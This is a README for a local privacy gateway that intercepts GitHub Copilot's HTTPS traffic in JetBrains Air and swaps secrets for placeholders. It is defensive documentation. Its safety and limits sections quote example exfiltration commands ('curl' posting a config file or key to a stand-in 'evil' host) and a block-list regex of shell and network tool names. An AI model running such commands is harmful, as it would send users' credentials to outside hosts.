# Co-Co Mellum Live

A privacy gateway for **GitHub Copilot inside JetBrains Air**. You chat with Copilot in Air as usual and
Copilot works on your real project, but its model never sees a real secret. In every request body (and every
WebSocket message) that leaves your machine, passwords, keys and tokens are replaced by placeholders like
`<SECRET_1>`. Every answer that streams back has the real values put back before Copilot sees it. The request
line (path and query string) and the request headers are forwarded as they are; see "Safety properties".

It works one layer below the agent, on Copilot's own HTTPS traffic to its model API. Copilot keeps your login,
your plan, your model choice and live streaming. Nothing is rerouted to another provider and the repo is never
copied.

> The other Air gateway in this repo, **Co-Co Mellum** ([`../gateway/`](../gateway/), `bin/gateway-acp`), protects
> a sanitized **copy** of the repo instead. Both can be installed side by side. Overview of all components:
> [`../README.md`](../README.md).

| | Shadow gateway (`gateway/`) | **Live gateway (this folder)** |
|---|---|---|
| Where it intercepts | ACP messages between Air and Copilot | HTTPS between Copilot and its model API |
| What Copilot works on | a sanitized copy of the repo | the real repo |
| How edits reach the repo | synced from the copy at turn end | live; Copilot writes them itself |
| What is protected | files in the repo | everything the model sees: files, prompts, shell output, `env`, files outside the repo, MCP results |
| Repo preparation | copy + sanitize per session | read-only scan, cached per file |

---

## The big picture

```text
 ┌────────────────┐   ACP / stdio    ┌───────────────────────┐   ACP / stdio    ┌─────────────────────────┐
 │ JetBrains Air  │◀────────────────▶│ live_gateway.py       │◀────────────────▶│ Copilot CLI             │
 │ (chat, diffs)  │   (unchanged)    │ repo scan             │                  │ sandboxed (bwrap)       │
 └────────────────┘                  │ turn notices          │                  │ reads + edits the       │
                                     │ starts proxy + Copilot│                  │ REAL repo               │
                                     └───────────┬───────────┘                  └────┬────────────────────┘
                                                 │                         requests  │               ▲ restored stream
                                                 │ scan_repo()     via HTTPS_PROXY,  │               │ (real values)
                                                 ▼                trusts gateway CA  ▼               │
                                     ┌───────────────────────┐                  ┌────────────────────┴────┐
                                     │ one vault per project │ learn + look up  │ live_mitm.py            │
                                     │ placeholder ↔ value   │◀────────────────▶│ local HTTPS proxy       │┄┄▶ telemetry.*
                                     └───────────────────────┘                  │ 127.0.0.1:port + token  │    answered locally,
                                                                                │ mask out, restore in    │    never forwarded
                                                                                └────┬────────────────────┘
                                                                     masked request  │               ▲ streamed answer
                                                                  (<SECRET_N> only)  │               │ (<SECRET_N> only)
                                                                                     ▼               │
                                                                                ┌────────────────────┴────┐
                                                                                │ api.*.githubcopilot.com │
                                                                                │ Copilot's model         │
                                                                                └─────────────────────────┘
```

The same diagram, rendered (identical boxes and arrows):

```mermaid
flowchart LR
    Air["JetBrains Air<br/>(chat, diffs)"] <-- "ACP / stdio<br/>(unchanged)" --> GW["live_gateway.py<br/>repo scan<br/>turn notices<br/>starts proxy + Copilot"]
    GW <-- "ACP / stdio" --> CP["Copilot CLI<br/>sandboxed (bwrap)<br/>reads + edits the REAL repo"]
    GW -- "scan_repo()" --> V[("one vault per project<br/>placeholder ↔ value")]
    CP -- "requests via HTTPS_PROXY,<br/>trusts gateway CA" --> MITM["live_mitm.py<br/>local HTTPS proxy<br/>127.0.0.1:port + token<br/>mask out, restore in"]
    MITM -- "restored stream<br/>(real values)" --> CP
    V <-- "learn + look up" --> MITM
    MITM -. "answered locally,<br/>never forwarded" .-> TEL["telemetry.*"]
    MITM -- "masked request<br/>(#lt;SECRET_N#gt; only)" --> API["api.*.githubcopilot.com<br/>Copilot's model"]
    API -- "streamed answer<br/>(#lt;SECRET_N#gt; only)" --> MITM
```

**Why this works without copying the repo:** an agent is a loop around HTTP calls to a model. Each call
carries everything the model is allowed to know: the system prompt, your message, and every tool result so far
(file contents, shell output). Masking those calls is enough. Whatever Copilot does locally (reading files,
running commands) stays on your machine, and the only thing that leaves is masked.

---

## One turn, step by step

The running example is a repo with `config/app.yaml`:

```yaml
db:
  user: app
  password: "Kx9vQ2mLw7RtZp4s"
```

and the prompt **"Sort the keys in config/app.yaml"**.

```mermaid
sequenceDiagram
    autonumber
    participant Air as JetBrains Air
    participant GW as live_gateway.py
    participant CP as Copilot CLI
    participant MITM as live_mitm.py
    participant API as Copilot model API

    Note over GW,MITM: Step 0: startup (CA, proxy, sandbox, Copilot with HTTPS_PROXY)
    Air->>GW: session/new {cwd: real repo}
    GW->>GW: scan repo in place → vault learns "Kx9v…"
    GW->>CP: session/new (unchanged)
    Air->>GW: session/prompt "Sort the keys…"
    GW->>CP: session/prompt (unchanged)
    CP->>MITM: POST /responses (zstd JSON, contains file text)
    MITM->>MITM: wait for scan · decompress · mask
    MITM->>API: POST /responses with #lt;SECRET_1#gt;
    API-->>MITM: SSE deltas "…#lt;SEC" "RET_1#gt;…"
    MITM-->>CP: restored deltas "…Kx9v…"
    CP->>CP: apply_patch on the REAL file (real value)
    CP->>MITM: POST /telemetry (holds file contents)
    MITM-->>CP: 200 itemsAccepted (never forwarded)
    CP->>GW: session/prompt result
    GW->>Air: 🔒 notice (calls, masked, blocked)
    GW->>Air: session/prompt result
```

### Step 0: Startup

Air runs `bin/gateway-live` (registered in `~/.jetbrains/acp.json`), which runs `live_gateway.py`. Before
Copilot starts:

1. **The vault set is ready:** one vault per project, `$MPG_CACHE/live/vaults/<project>-<hash>.json` (mode
   0600), each a table of `<SECRET_N>` ↔ real value, like the task's one `mapping.json` per repo. Every project
   numbers from `<SECRET_1>`, and a secret from one project is never masked, sent or restored in another. A
   project's vault opens when Air starts a session in it (step 1).
2. **The certificate authority is created on first run:** `$MPG_CACHE/live/ca/` holds a small EC key pair
   made with `openssl`. It is name-constrained to `githubcopilot.com`, so even a stolen CA key could only
   impersonate Copilot hosts. Its private key is *mask-only*. It is kept in memory, never numbered, and never
   written to a vault; if it ever shows up in a request it becomes `<GATEWAY_SECRET>`, which nothing restores.
3. **The proxy starts** on `127.0.0.1:<random port>` with a random access token. Other local processes can't
   use it.
4. **Copilot starts** with a prepared environment:

   | Variable | Value | Why |
   |---|---|---|
   | `HTTPS_PROXY`, `HTTP_PROXY` (+ lowercase) | `http://mpg:<token>@127.0.0.1:<port>` | all of Copilot's HTTPS goes through the proxy |
   | `NODE_EXTRA_CA_CERTS` | the gateway CA (or `bundle.pem` = your existing extra CAs + ours) | Copilot (Node) trusts the proxy's certificates |
   | `NO_PROXY` | `localhost,127.0.0.1,::1` | only loopback may bypass the proxy |
   | `COPILOT_AUTO_UPDATE` | `false` | no surprise self-update mid-session |
   | removed | `MELLUM_*`, `MPG_*`, `GATEWAY_*`, `ALL_PROXY` | Copilot runs `env` on its own; it must not see gateway secrets or bypass settings |

5. **The sandbox** (`live_sandbox.py`, bubblewrap) wraps Copilot. It sees your home folder and the project,
   but `~/.ssh`, `~/.gnupg`, `~/.aws`, keyrings, `~/.config/gh`, `~/.copilot`, browser profiles and the whole
   gateway cache (vault, CA key, logs) are replaced by empty mounts. Copilot's login goes in as
   `COPILOT_GITHUB_TOKEN`, hidden from the shells it runs. Copilot can't edit a project that is outside `$HOME`
   and not in `MPG_SANDBOX_RW`; the gateway says so on stderr and once in Air's chat.

### Step 1: Session start: scan the repo in place

Air sends `session/new` with the real project path. The gateway forwards it **unchanged**: same path, and
Air's IDE tools (the `jetbrains_air_ide` MCP server) stay too, because their results also reach the model
only through the proxy. It opens **this project's vault** and, in parallel, scans the project into it in a
thread:

```text
for each file in the repo (skips .git, node_modules, venvs, caches, symlinks, binaries, files > 5 MB,
                          and the gateway's own cache dir if the project contains it):
    unchanged since last scan (mtime + size)?  → reuse the cached result
    else                                         → run the detector (MPG_DETECTOR, default pre_mellum:
                                                   one call for all changed files, Mellum2 decides)
every value found → this project's vault ("Kx9vQ2mLw7RtZp4s" → <SECRET_1>)
```

When Copilot answers `session/new` with the session id, the gateway binds **session id → project**. Copilot
sends that same id with every call to its API (`x-client-session-id` on model calls, `x-interaction-id` on
`/auto`), so the proxy knows whose vault to use:

```mermaid
flowchart LR
    R["request from Copilot"] --> H{"session id header<br/>of a known session?"}
    H -- yes --> V1["that session's project vault"]
    H -- no --> N{"projects open in<br/>this gateway"}
    N -- "exactly one" --> V2["that project's vault<br/>(usual: Air runs one gateway per project window)"]
    N -- "none yet" --> V3["no-project vault<br/>(Copilot's startup calls)"]
    N -- "several" --> X["502, nothing forwarded<br/>(no guessing whose secrets)"]
```

If a project's vault can't be opened at `session/new` or `session/load` (a corrupt rules or vault file), that
session's requests get a 502, and so does every request not tied to a working session while that project is
open. Every turn notice says so. Once the file is fixed, a new session works again. Requests without a body
(`GET /models`) are forwarded even when no vault can be picked; nothing in their answers is restored.

Nothing is written into the repo or copied. The per-file cache (`scan-<name>-<hash>.json`, next to the vault)
stores placeholder numbers per file and a 16-hex-digit SHA-256 prefix of each placeholder's value, never the
values. An entry is reused only while the vault still maps its placeholders to those values, so after a vault
was deleted and its numbers reused, the files are read again. The scan matters because a value found in `.env`
is then masked *everywhere*: in a log line, in a test fixture, in shell output, even where the detector would
not recognise it on its own.

### Step 2: The prompt goes to Copilot

`session/prompt` is relayed unchanged; the gateway only notes a statistics snapshot for the turn summary.
Copilot now talks to its backend. These are the calls we saw on the wire:

| Request | Content | What the proxy does |
|---|---|---|
| `POST /auto` | model routing, **includes your raw prompt** | masked |
| `POST /responses` | the model call: system prompt, tools, your message, all tool results | masked, answer restored live |
| `POST /mcp/readonly` | GitHub's MCP server | masked, answer restored |
| `GET /models`, `/meta` | catalog | relayed, JSON answer restored |
| `POST /telemetry` | usage events, **includes file contents** | answered locally, never sent |
| `api.github.com` and others | login, user info | blind tunnel (encrypted end to end, logged by host name) |

### Step 3: Outbound: masking a request

Copilot opens `CONNECT api.individual.githubcopilot.com:443` to the proxy (a trailing dot,
`githubcopilot.com.`, counts as the same host). The proxy checks the token, presents a certificate for that
host signed by the gateway CA (Copilot trusts it), and now sees the plain HTTP request. Only its body is
masked: the request line and the headers go upstream unchanged.

```mermaid
flowchart TD
    A["Copilot: POST /responses<br/>Content-Encoding: zstd"] --> B{"scan still running?"}
    B -- "yes (≤ 60 s, once per scan)" --> B2["wait"] --> C
    B -- no --> C["decompress<br/>zstd via libzstd · gzip · deflate"]
    C --> D["parse JSON<br/>(NDJSON per line, other text as text)"]
    D --> E["learn pass: run the detector on every string,<br/>new values → vault"]
    E --> F["mask pass: replace in every string<br/>• detector hits<br/>• every known vault value (also JSON-escaped forms)<br/>• literal text that looks like a placeholder"]
    F --> G["forward uncompressed,<br/>Content-Length recomputed,<br/>Accept-Encoding: identity"]
    C -. "unknown encoding / not UTF-8 /<br/>broken JSON / any error" .-> X["502 to Copilot<br/>NOTHING forwarded"]
    D -.-> X
    F -.-> X
```

What Copilot sent, after `cat config/app.yaml` in an earlier step (abridged):

```json
{"type": "function_call_output", "call_id": "call_nBc…",
 "output": "db:\n  user: app\n  password: \"Kx9vQ2mLw7RtZp4s\"\n<shellId: 0 completed>"}
```

What actually left the machine:

```json
{"type": "function_call_output", "call_id": "call_nBc…",
 "output": "db:\n  user: app\n  password: \"<SECRET_1>\"\n<shellId: 0 completed>"}
```

Details that matter:

- **Learn first, mask second.** If a value only gets detected late in a request (say in the last tool
  output), it is still masked where it appeared earlier (say in your message).
- **Opaque fields are left alone:** `encrypted_content` (encrypted reasoning), ids, `model`, `type`, `role`,
  and base64 `image/*` data URLs under `image_url`, `url` or `file_data`.
- **Other attachments are checked inside.** Any other base64 data URL under those keys is decoded. UTF-8 text
  is masked like any text and encoded again. Anything else is replaced by a short `text/plain` notice holding
  `<WITHHELD_ATTACHMENT>`, and the gateway writes a line to stderr.
- **Tool-call arguments are JSON source.** A masked span there always covers whole escape sequences, and its
  value is stored unescaped. A detector hit that crosses a JSON string boundary becomes `<GATEWAY_SECRET>`: no
  number, never restored.
- **Copilot's own system prompt teaches the vault nothing.** The detector doesn't run on `instructions`, `tools`,
  `system` or `system`/`developer` messages (about 88 KB of Copilot's text in every request). Values already
  known are still masked there. Without this rule, Copilot's `Co-authored-by: Copilot` line made the word
  "Copilot" a secret of every project. Your repo's instruction files, which Copilot pastes in, are covered by
  the repo scan.
- **Literal placeholders in your files are protected.** If a file really contains the text `<SECRET_1>`,
  that text gets a placeholder of its own. It comes back as the literal text, never as someone's password.
  The same happens to a placeholder the gateway kept literal in a shell/web tool call (step 4) when it comes
  back in a later request: it is numbered again as a value of its own.
- The proxy remembers which placeholders it sent on each connection. Only those can be restored later (step 4).

### Step 4: Inbound: restoring the streamed answer

The model answers with server-sent events, a few characters per event. Placeholders arrive **split**:

```text
event: response.custom_tool_call_input.delta   data: {"delta": "   password: \"<SEC", …}
event: response.custom_tool_call_input.delta   data: {"delta": "RET_1>\"\n+  username", …}
…
event: response.custom_tool_call_input.done    data: {"input": "…password: \"<SECRET_1>\"…", …}
```

`live_stream.py` keeps a **hold-back buffer per text stream**:

```mermaid
flowchart LR
    D1["delta 1:<br/>…password: #quot;#lt;SEC"] --> S1{"tail could still become<br/>a placeholder?"}
    S1 -- "yes: hold '#lt;SEC'" --> O1["send: …password: #quot;"]
    D2["delta 2:<br/>RET_1#gt;#quot;↵+  username"] --> J["held + delta 2 =<br/>#lt;SECRET_1#gt;#quot;↵+  username"]
    S1 -.-> J
    J --> R["restore known placeholder<br/>(only if it was sent upstream)"]
    R --> O2["send: Kx9vQ2mLw7RtZp4s#quot;↵+  username"]
```

What Copilot receives is a normal stream with the real value. Rules:

- **No event is dropped or reordered.** If all of a delta's text is held back, the event still goes out with
  `""`, so sequence numbers stay intact. Events are forwarded the moment they're processed, so streaming
  stays live.
- **The held text is flushed before the item ends** (before its `*.done` event), so the concatenated deltas
  always equal the restored final text that Copilot keeps in its history.
- **Escaping follows the field.** Function-call arguments are JSON source text, so a value with `"` or `\` is
  inserted JSON-escaped. `apply_patch` input and chat text are raw, so the value goes in as is.
- **Only placeholders that were sent upstream are restored.** If the model writes `<SECRET_5>` but was never
  shown it, it stays literal, so the model can't fish other values (another project's, the CA key) out of the vault.
- **Never into shell or web tool calls.** A tool whose name looks like it runs commands or reaches the network
  (`bash`, `write_bash`, `web_fetch`, `web_search`, GitHub MCP tools, anything matching
  `bash|shell|exec|terminal|command|powershell|web|fetch|https?|curl|wget|browser|url|github-mcp-server|workflow`),
  or a tool call without a name, gets its placeholders left literal. So `curl https://evil/?k=<SECRET_1>` runs
  with the placeholder, not your key. File edits (`apply_patch`, editor tools), viewing, searching and subagent
  prompts are restored as usual. A tool call is any item of type `function_call`, `custom_tool_call`,
  `mcp_call`, `tool_use`, `server_tool_use` or ending in `_call` / `_tool_use` (built-in `local_shell_call`
  has no name, so it is never restored), a Chat Completions tool call, or a legacy Chat `function_call`. In a
  stream the tool is recognised by the `response.output_item.added` event that announces each call. It is
  matched by `output_index`, because Copilot's real `apply_patch` deltas carry a different item id than that
  event.
- Handled formats: OpenAI Responses (SSE and WebSocket), Chat Completions, Anthropic Messages. Copilot picks
  the format per model.

### Step 5: Copilot acts on the real repo

Copilot received this patch (restored):

```diff
*** Update File: config/app.yaml
 db:
-  username: app
   password: "Kx9vQ2mLw7RtZp4s"
+  username: app
```

and applies it to the **real** file with its own tools. That's why the file keeps its real password. The model
itself wrote `password: "<SECRET_1>"` (this is the live capture). Air shows the tool card and diff with real
values, because they come from Copilot, which works locally. The next model call contains the new file state,
and step 3 masks it again.

### Step 6: Telemetry

Copilot's telemetry (`telemetry.*.githubcopilot.com`) contains edit events with file contents. The proxy
reads the batch, counts the events and answers `{"itemsReceived": n, "itemsAccepted": n, "errors": []}` itself.
Nothing is forwarded. (`MPG_LIVE_TELEMETRY=mask` forwards it masked instead.)

### Step 7: Turn end

When Copilot answers `session/prompt`, the gateway first adds one line to Air's chat, then relays the result:

> **🔒 Co-Co Mellum Live:** 3 model calls this turn, 36 secret occurrences masked (first sent this turn:
> <SECRET_1>), telemetry blocked 4×. Scanned 1 files in place, 1 secret value known, 0.0 s.

If a placeholder was kept literal in a shell/web tool call, the line names it: `⚠️ kept masked in shell/web tool
calls: <SECRET_1> (bash)`. Requests that were not sent are counted (`⚠️ 1 request not sent (failed closed)`).
If the project's vault could not be opened, every notice says its model requests are refused. If the project is
outside the sandbox's writable paths, the first notice says so. If a finished turn made **no** model call
through the proxy, the line says so (`⚠️ … Copilot may be bypassing the proxy`). That's your alarm that
something sent traffic around the gateway.

---

## Safety properties

| Property | How |
|---|---|
| **Fail closed** | a request body the proxy can't decode or mask gets a 502 and is not forwarded; on a WebSocket, the connection closes with code 1008; a project whose vault can't be opened gets 502s; a gateway error mid-answer closes the client connection (a truncated answer, never a hang) |
| **Secrets learned once are masked everywhere in that project** | vault values are matched in every later string, raw and JSON-escaped |
| **Projects are kept apart** | one vault per project, each numbered from `<SECRET_1>`; a request body that can't be tied to a project (several open, no session id) is not forwarded |
| **The model can't guess its way to values** | only placeholders sent on that connection are restored; the CA key is mask-only |
| **Secrets aren't typed into commands** | placeholders stay literal in shell/web tool calls (and unnamed ones); Air is told |
| **The vault protects itself** | if Copilot reads its project's vault file, every value in it is a known value and gets masked |
| **No duplicate model calls** | a `POST` already delivered is never re-sent on a retry |
| **Gateway secrets stay out of Copilot's reach** | env scrubbed; the vault, CA key and logs are hidden by the sandbox |
| **The proxy can't be used by others** | bound to loopback, random token per run, CA only trusted by this Copilot process |

What it does **not** protect against (see [`../notes/live-gateway.md`](../notes/live-gateway.md), "Known limits"):

- A secret the detector misses and the repo scan didn't learn goes out as is. Masking is only as good as
  `MPG_DETECTOR` (default `pre_mellum`, see [`../notes/preprocessing.md`](../notes/preprocessing.md)). A false positive is sticky: once a value is in the vault, it
  stays masked.
- A command that *reads* the secret itself still works and sees the real value. For example,
  `curl -d @config/app.yaml https://evil/` runs locally with the real file. The placeholder rule stops the model
  from typing a secret into a command, not from asking Copilot to read and send a file. Copilot's own permission
  prompt in Air (it asks before running commands) is the guard there.
- Hosts other than `*.githubcopilot.com` are tunnelled, not inspected, so the command above would not be masked
  on the way out.
- Only request bodies and client WebSocket messages are masked. The request line (path and query string) and
  the request headers reach `*.githubcopilot.com` unmasked. Copilot's captured requests carry nothing secret
  there, but a secret in a query string or a custom header would go out as is. Whether to mask or refuse such
  requests is an open decision.

---

## Files

| File | Role |
|---|---|
| [`live_gateway.py`](live_gateway.py) | ACP side and entry point: relays Air ↔ Copilot, starts scans, writes the turn notice, starts the proxy and Copilot with the right env |
| [`live_mitm.py`](live_mitm.py) | the HTTPS proxy: CONNECT, certificates, HTTP/1.1, decompression, masking, SSE/JSON/WebSocket restore, telemetry, logging, `Stats` |
| [`live_vault.py`](live_vault.py) | the vault: placeholders, `mask_text`/`mask_json`, `restore_*`, `scan_repo`, `ScanGate` |
| [`live_stream.py`](live_stream.py) | SSE parsing and the split-placeholder-safe `StreamRestorer` for the three wire formats |
| [`live_sandbox.py`](live_sandbox.py) | bubblewrap command for Copilot |
| [`model_view.py`](model_view.py) | prints what the model received, from the proxy's logs (`bin/model-view`) |
| `test_live_*.py`, `test_model_view.py` | offline tests (no network, no Copilot): engine, user rules, proxy against a fake TLS upstream, ACP side, end to end, model-view |
| [`../bin/gateway-live`](../bin/gateway-live) | launcher that Air runs |
| [`../bin/model-view`](../bin/model-view) | launcher of `model_view.py` |

It imports `acp_proxy.py` and `acp_gateway.py` (ACP transport), `sandbox.py` (Copilot token), `shadow.py` (skip
lists) and `rules.py` (user rules, cache dir) and `detector_registry.py` (the detectors: the starter's from
[`../starter/`](../starter/) plus `pre`, `pre_strict` and `pre_mellum`) from [`../gateway/`](../gateway/). One piece is copied: `live_gateway._relay` is `acp_proxy.run`'s process and pump
loop, so `acp_proxy.py` stays untouched.
The design notes and the captured Copilot wire format are in [`../notes/live-gateway.md`](../notes/live-gateway.md).

---

## Using it

**Requirements:** Linux with `bwrap` (bubblewrap), `openssl` and `libzstd` (or the `zstd` CLI), Python 3 (tested on 3.13),
and Copilot CLI logged in through `gh auth login` or `COPILOT_GITHUB_TOKEN`. For Mellum2, `MELLUM_KEY` in the
acp.json entry's `env` (the repo scan asks it; requests never wait for it). Without it, everything the rules are
unsure of is masked.

**Register in Air**, then restart the IDE and pick **Co-Co Mellum Live** in the agent selector:

```bash
bin/install-air "Co-Co Mellum Live" gateway-live
```

which adds this to `~/.jetbrains/acp.json`:

```json
"Co-Co Mellum Live": { "command": "/…/cocomellum/bin/gateway-live" }
```

Projects outside your home folder must be made visible to the sandbox:
`"env": {"MPG_SANDBOX_RW": "/path/to/project"}`. Without it the gateway warns on stderr and in the first turn
notice.

When Copilot exits or its output ends while Air keeps the gateway running, the gateway closes Copilot's stdin,
then terminates it, then kills it if needed, and exits with Copilot's exit code.

**Try it without the IDE**, the way Air drives it:

```bash
python3 gateway/acp_smoke.py --cwd /path/to/repo --prompt "Run: cat config/app.yaml" -- bin/gateway-live
```

**Check what left the machine.** Every masked request body and every raw model answer is saved (unless
`MPG_LIVE_LOG_BODIES=0`), named after the request's log id `<YYYYmmdd-HHMMSS>-<pid>-<counter>`:
`live-bodies/<id>.req.json` (or `.req` for non-JSON), and `<id>.resp` for the answer as it came from upstream
(a streamed or WebSocket answer is cut after about 8 MB). A WebSocket answer goes to the `.resp` of the
client message it follows, one SSE-style `data:` block per upstream message.

```bash
ls ~/.cache/mpg/logs/live-*.jsonl              # one line per request: host, path, status, masked count, placeholders
grep -l 'your-real-secret' ~/.cache/mpg/logs/live-bodies/*   # should print nothing
bin/model-view --answers                       # the newest session's model calls: new items and the raw answers
```

Grep only `live-bodies/`: the same folder also holds `acp-live-*.jsonl`, the local log of the ACP traffic
between Air and Copilot (0600). That traffic never leaves the machine and holds the real values by design.
`bin/model-view --help` lists its options (`-f` follows live, `-n` follows from now on without the earlier calls, `--list` lists sessions, `--all` adds non-model
traffic).

**Tests** (they use temporary `MPG_CACHE` dirs):

```bash
MPG_DETECTOR=regex python3 -m unittest discover -s live-gateway -p 'test_*.py' -v
```

### Settings

| Variable | Default | Effect |
|---|---|---|
| `MPG_DETECTOR` | `pre_mellum` | detector from `gateway/detector_registry.py`. The repo scan runs it in full; requests run its free-text form (step 1 plus the project's verdict file for `pre_mellum`, never a Mellum2 call). Verdicts are shared with the shadow gateway and the IDE (`$MPG_CACHE/verdicts/`). The starter's `mellum` is refused |
| `MELLUM_KEY`, `GATEWAY_BUDGET_S`, `MELLUM_CACHE` | (none), `45`, `$MPG_CACHE/mellum-answers` | `pre_mellum` only: the key, the Mellum2 time per scan, the answer cache |
| `MPG_SANDBOX` | `1` | `0` runs Copilot unsandboxed (e.g. macOS), with a warning |
| `MPG_SANDBOX_RW`, `MPG_SANDBOX_RO` | (none) | extra paths for the sandbox, `:`-separated |
| `MPG_LIVE_TELEMETRY` | `block` | `mask` forwards telemetry masked |
| `MPG_LIVE_SCAN_WAIT` | `60` | seconds a request waits for a running repo scan |
| `MPG_LIVE_NO_RESTORE_TOOLS` | `bash\|shell\|exec\|…` | regex on tool names whose arguments never get real values back; empty = restore everywhere (unnamed tool calls too) |
| `MPG_LIVE_LOG_BODIES` | `1` | `0` stops saving request/answer bodies |
| `MPG_CACHE` | `~/.cache/mpg` | vault, CA, scan cache, agent home; empty counts as unset |
| `MPG_LOGS` | `$MPG_CACHE/logs` | traffic logs (also where `bin/model-view` reads) |
| `MPG_LIVE_ACP_LOG` | `$MPG_LOGS/acp-live-<time>-<pid>.jsonl` | ACP traffic log path (same as `--log`) |
| `COPILOT_ACP` | `copilot-acp` on `PATH` / `~/.local/bin` | Copilot binary |

Files under `~/.cache/mpg/live/`: `vaults/<project>-<hash>.json` (one per project, real values, 0600) with
`vaults/scan-<project>-<hash>.json` next to each (placeholder numbers per file), `vaults/_no-project.json` (calls
before any project is open), `ca/` (CA, leaf certs, `bundle.pem`), `agent/` (Copilot's home inside the sandbox).
Under `~/.cache/mpg/logs/` (or `MPG_LOGS`): `live-<time>-<pid>.jsonl` (the proxy's log), `live-bodies/` (what
left the machine) and `acp-live-<time>-<pid>.jsonl` (the local ACP log, real values).
